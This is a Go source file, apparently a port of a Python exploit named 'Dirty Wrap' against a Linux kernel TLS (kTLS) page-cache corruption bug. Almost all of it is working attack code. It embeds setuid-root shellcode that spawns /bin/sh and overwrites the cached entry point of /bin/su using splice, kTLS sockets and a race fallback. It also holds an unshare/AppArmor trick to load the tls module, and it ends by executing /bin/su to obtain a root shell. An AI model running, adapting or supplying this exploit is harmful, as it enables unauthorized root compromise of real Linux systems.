//go:build linux

// Dirty Wrap - a page cache corruption bug in the Linux tls module.
//
// Go port of DirtyWrap_astra.py.
// Original: SPDX-License-Identifier: MIT, Copyright (c) 2026 Juan Agustin Niccolini.
//
// Astra/ET_EXEC patched version:
//   * e_entry is translated to a file offset through the PT_LOAD program
//     headers instead of assuming a PIE layout (vaddr == file offset).
//     Works for both ET_DYN (PIE) and ET_EXEC (non-PIE, e.g. Astra Linux) su.
//   * ELF64 validation + short-read guards.
//
// Build (static, single file):
//   GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go build -trimpath -ldflags "-s -w" -o dirtywrap_astra .
//
// Run as an unprivileged user. On success it exec()s /bin/su, which now begins
// with our shellcode and opens a root shell. For authorized testing only.
package main

import (
	"bytes"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"os"
	"os/exec"
	"runtime"
	"sync/atomic"
	"syscall"
	"unsafe"
)

// --- Linux socket option / flag constants -----------------------------------
const (
	solTCP      = 6      // IPPROTO_TCP
	tcpULP      = 31     // attach a kernel upper-layer protocol
	solTLS      = 282    // setsockopt level for kTLS (linux/tls.h)
	tlsTX       = 1      // install the transmit-side crypto_info
	msgMore     = 0x8000 // "more data coming": hold the TLS record open
	msgDontwait = 0x40   // non-blocking recv
	spliceFMore = 4      // splice "more data coming": also holds the record open

	pageSize = 4096
)

// AES-GCM-128 crypto_info with an all-zero key: version = TLS 1.2 (0x0303),
// cipher_type = 51 (TLS_CIPHER_AES_GCM_128), then 37 zero bytes (iv/key/salt/seq).
var tlsCryptoInfo = append([]byte{0x03, 0x03, 0x33}, make([]byte, 37)...)

// 34-byte x86-64 shellcode written over the ELF entry point: setuid(0) then
// execve("/bin/sh"). The next run of /bin/su (setuid root) runs it as root.
var payload = mustHex(
	"31ff" + // xor edi, edi
		"6a69" + "58" + // push 0x69 ; pop rax   (__NR_setuid)
		"0f05" + // syscall               -> setuid(0)
		"31d2" + // xor edx, edx
		"52" + // push rdx              (string terminator)
		"48b82f62696e2f736800" + // movabs rax, "/bin/sh\0"
		"50" + // push rax
		"4889e7" + // mov rdi, rsp          (rdi = "/bin/sh")
		"52" + // push rdx              (argv NULL)
		"57" + // push rdi              (argv[0])
		"4889e6" + // mov rsi, rsp          (rsi = argv)
		"6a3b" + "58" + // push 0x3b ; pop rax   (__NR_execve)
		"0f05", // syscall               -> execve("/bin/sh", argv, NULL)
)

const target = "/bin/su"

func mustHex(s string) []byte {
	b, err := hex.DecodeString(s)
	if err != nil {
		panic(err)
	}
	return b
}

func die(format string, a ...any) {
	fmt.Fprintf(os.Stderr, format+"\n", a...)
	os.Exit(1)
}

// --- raw syscall wrappers ----------------------------------------------------

// spliceRaw(fdIn, fdOut, n, flags) with NULL offsets (uses the file offsets).
func spliceRaw(fdIn, fdOut, n, flags int) {
	_, _, _ = syscall.Syscall6(syscall.SYS_SPLICE,
		uintptr(fdIn), 0, uintptr(fdOut), 0, uintptr(n), uintptr(flags))
}

func vmspliceRaw(fd int, iov *syscall.Iovec, nr, flags int) {
	_, _, _ = syscall.Syscall6(syscall.SYS_VMSPLICE,
		uintptr(fd), uintptr(unsafe.Pointer(iov)), uintptr(nr), uintptr(flags), 0, 0)
}

func setsockoptBytes(fd, level, opt int, val []byte) error {
	_, _, e := syscall.Syscall6(syscall.SYS_SETSOCKOPT,
		uintptr(fd), uintptr(level), uintptr(opt),
		uintptr(unsafe.Pointer(&val[0])), uintptr(len(val)), 0)
	if e != 0 {
		return e
	}
	return nil
}

func sendBytes(fd int, b []byte, flags int) error {
	if len(b) == 0 {
		return nil
	}
	return syscall.Sendto(fd, b, flags, nil)
}

// newLoopbackSocket: bind 127.0.0.1:0, then connect to ourselves.
func newLoopbackSocket() int {
	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_STREAM|syscall.SOCK_CLOEXEC, 0)
	if err != nil {
		die("[!] socket: %v", err)
	}
	if err := syscall.Bind(fd, &syscall.SockaddrInet4{Addr: [4]byte{127, 0, 0, 1}}); err != nil {
		die("[!] bind: %v", err)
	}
	sa, err := syscall.Getsockname(fd)
	if err != nil {
		die("[!] getsockname: %v", err)
	}
	if err := syscall.Connect(fd, sa); err != nil {
		die("[!] connect: %v", err)
	}
	return fd
}

func pread(f *os.File, size int, off int64) []byte {
	b := make([]byte, size)
	n, _ := f.ReadAt(b, off)
	return b[:n]
}

// --- open the target and locate the code to overwrite ------------------------

// resolveEntryOffset validates `path` as a little-endian ELF64 image and
// translates e_entry into a file offset through the PT_LOAD program headers.
func resolveEntryOffset(path string, payloadLen int) (*os.File, int64, int64) {
	f, err := os.Open(path)
	if err != nil {
		die("[!] cannot open %s: %v", path, err)
	}
	st, err := f.Stat()
	if err != nil {
		die("[!] cannot stat %s: %v", path, err)
	}
	fsize := st.Size()

	hdr := pread(f, 64, 0)
	if len(hdr) < 64 || !bytes.Equal(hdr[:4], []byte("\x7fELF")) {
		var first []byte
		if len(hdr) > 32 {
			first = hdr[:32]
		} else {
			first = hdr
		}
		die("[!] %s is not an ELF file (first bytes: %q). "+
			"Point TARGET at a setuid-root ELF64 binary.", path, first)
	}
	if hdr[4] != 2 { // ELFCLASS64
		die("[!] %s is not a 64-bit ELF (EI_CLASS=%d); "+
			"the embedded shellcode is x86-64 only.", path, hdr[4])
	}
	if hdr[5] != 1 { // ELFDATA2LSB
		die("[!] %s is not little-endian (EI_DATA=%d).", path, hdr[5])
	}

	eEntry := binary.LittleEndian.Uint64(hdr[24:32])
	ePhoff := binary.LittleEndian.Uint64(hdr[32:40])
	eShoff := binary.LittleEndian.Uint64(hdr[40:48])
	ePhentsize := binary.LittleEndian.Uint16(hdr[54:56])
	ePhnum := uint64(binary.LittleEndian.Uint16(hdr[56:58]))
	eShentsize := binary.LittleEndian.Uint16(hdr[58:60])

	// Extended numbering: real phnum lives in sh_info of section header 0.
	if ePhnum == 0xFFFF {
		if eShoff == 0 || eShentsize == 0 {
			die("[!] %s: PN_XNUM but no section header table", path)
		}
		sh0 := pread(f, int(eShentsize), int64(eShoff))
		if len(sh0) < 48 {
			die("[!] %s: short read on section header 0 (PN_XNUM)", path)
		}
		ePhnum = uint64(binary.LittleEndian.Uint32(sh0[44:48]))
	}

	entryOff := int64(-1)
	for i := uint64(0); i < ePhnum; i++ {
		ph := pread(f, int(ePhentsize), int64(ePhoff+i*uint64(ePhentsize)))
		if len(ph) < 56 {
			break
		}
		pType := binary.LittleEndian.Uint32(ph[0:4])
		pOffset := binary.LittleEndian.Uint64(ph[8:16])
		pVaddr := binary.LittleEndian.Uint64(ph[16:24])
		pFilesz := binary.LittleEndian.Uint64(ph[32:40])
		if pType == 1 && pVaddr <= eEntry && eEntry < pVaddr+pFilesz { // PT_LOAD
			entryOff = int64(eEntry - pVaddr + pOffset)
			break
		}
	}

	if entryOff < 0 {
		die("[!] e_entry=%#x is not covered by any PT_LOAD segment", eEntry)
	}
	if entryOff+int64(payloadLen) > fsize {
		die("[!] payload at file offset %#x overruns file (size %d)", entryOff, fsize)
	}
	fmt.Printf("[+] %s: ELF64, size=%d, e_entry=%#x, entry file offset=%#x\n",
		path, fsize, eEntry, entryOff)
	return f, entryOff, fsize
}

// firstWrongByte: index of the first payload byte not yet written, -1 once fully
// written, -2 if the read came back short.
func firstWrongByte(f *os.File, entryOff int64) int {
	cur := pread(f, len(payload), entryOff)
	if len(cur) < len(payload) {
		return -2
	}
	for i := range payload {
		if cur[i] != payload[i] {
			return i
		}
	}
	return -1
}

func main() {
	// --- open the target and locate the code to overwrite --------------------
	f, entryOff, _ := resolveEntryOffset(target, len(payload))
	targetFD := int(f.Fd())

	// --- kTLS socket: loopback self-connect, then attach the TLS ULP ---------
	sockFD := newLoopbackSocket()

	// Make tls.ko available even when it is not already loaded: create a bond
	// interface inside a fresh user+net namespace (autoloads bonding -> tls).
	// aa-exec runs it under the "rpm" AppArmor profile; "|| ..." falls back to
	// a plain unshare on hosts where AppArmor is not in the way.
	unshareBond := "unshare -Urn ip l a x type bond 2>/dev/null"
	c := exec.Command("/bin/sh", "-c", "aa-exec -p rpm "+unshareBond+" || "+unshareBond)
	c.Stdout = os.Stdout
	c.Stderr = os.Stderr
	_ = c.Run()

	if err := setsockoptBytes(sockFD, solTCP, tcpULP, []byte("tls")); err != nil {
		die("[!] setsockopt(TCP_ULP, tls): %v", err)
	}
	if err := setsockoptBytes(sockFD, solTLS, tlsTX, tlsCryptoInfo); err != nil {
		die("[!] setsockopt(TLS_TX): %v", err)
	}

	// --- plumbing ------------------------------------------------------------
	var p [2]int
	if err := syscall.Pipe(p[:]); err != nil {
		die("[!] pipe: %v", err)
	}
	pipeR, pipeW := p[0], p[1]

	sp, err := syscall.Socketpair(syscall.AF_UNIX, syscall.SOCK_STREAM|syscall.SOCK_CLOEXEC, 0)
	if err != nil {
		die("[!] socketpair: %v", err)
	}
	spA, spB := sp[0], sp[1]

	// One-byte iovec for the race route's vmsplice (iovec{base = buf, len = 1}).
	gadgetBuf := make([]byte, 4096)
	gadgetIov := syscall.Iovec{Base: &gadgetBuf[0], Len: 1}

	// Shared state between the main goroutine and the race-route helper:
	//   step        - handshake flag driving the helper
	//   payload_box - the bytes the helper should send
	var (
		step       atomic.Int32
		payloadBox atomic.Pointer[[]byte]
	)
	initBox := []byte{0x90}
	payloadBox.Store(&initBox)

	go func() {
		// Race route helper: send on `sock` when the main thread cues it.
		for {
			switch step.Load() {
			case 1:
				pb := *payloadBox.Load()
				_ = sendBytes(sockFD, pb[:1], msgMore) // first a single byte
				step.Store(2)
			case 3:
				pb := *payloadBox.Load()
				_ = sendBytes(sockFD, pb, msgMore) // then the full payload
				step.Store(4)
			default:
				runtime.Gosched()
			}
		}
	}()

	// --- main overwrite loop -------------------------------------------------
	deterministic := true
	pos := firstWrongByte(f, entryOff)
	if pos == -2 {
		die("[!] short read at the payload offset - target layout unexpected")
	}
	for pos >= 0 {
		// Do at most one page's worth, and never straddle a page boundary.
		n := len(payload) - pos
		if rem := pageSize - int((entryOff+int64(pos))%pageSize); n > rem {
			n = rem
		}

		if deterministic {
			// Splice the target's page-cache pages into a TLS record held open
			// with MSG_MORE, splice 16 adjacent TCP-sourced bytes so the next
			// clone coalesces instead of adding a new entry, then a MSG_MORE
			// send() whose payload lands on the stale copy cursor - i.e. onto
			// the file pages.
			_, _ = syscall.Seek(targetFD, entryOff+int64(pos), 0)
			spliceRaw(targetFD, pipeW, n, 0)
			spliceRaw(pipeR, sockFD, n, spliceFMore)
			_ = sendBytes(spA, bytes.Repeat([]byte("C"), 16), 0)
			spliceRaw(spB, pipeW, 16, 0)
			spliceRaw(pipeR, sockFD, 16, spliceFMore)
			_ = sendBytes(sockFD, payload[pos:pos+n], msgMore)
		} else {
			// Race route for kernels without splice_to_socket: the helper
			// thread's two sends interleave with the splices to produce the
			// same coalescing.
			if n > 15 {
				n = 15
			}
			filler := 16 - n
			pb := make([]byte, 0, 1+n)
			pb = append(pb, 0x90)
			pb = append(pb, payload[pos:pos+n]...)
			payloadBox.Store(&pb)
			step.Store(1)
			for step.Load() != 2 {
				runtime.Gosched()
			}
			_ = sendBytes(spA, bytes.Repeat([]byte("C"), filler), 0)
			_, _ = syscall.Seek(targetFD, entryOff+int64(pos), 0)
			spliceRaw(targetFD, pipeW, n, 0)
			spliceRaw(spB, pipeW, filler, 0)
			vmspliceRaw(pipeW, &gadgetIov, 1, 0)
			step.Store(3)
			spliceRaw(pipeR, sockFD, n+filler+1, 0)
			for step.Load() != 4 {
				runtime.Gosched()
			}
			step.Store(0)
		}

		// Flush the record, then drain anything readable without blocking.
		_ = sendBytes(sockFD, []byte("Z"), 0)
		rbuf := make([]byte, 1<<20)
		_, _, _ = syscall.Recvfrom(sockFD, rbuf, msgDontwait)

		// If the deterministic route made no progress this pass, drop to the race route.
		nxt := firstWrongByte(f, entryOff)
		if nxt == -2 {
			die("[!] short read mid-loop - aborting")
		}
		if deterministic && nxt == pos {
			deterministic = false
		}
		pos = nxt
	}

	// /bin/su's page cache now begins with our shellcode; exec it to get root.
	if err := syscall.Exec(target, []string{target}, os.Environ()); err != nil {
		die("[!] exec %s: %v", target, err)
	}
}
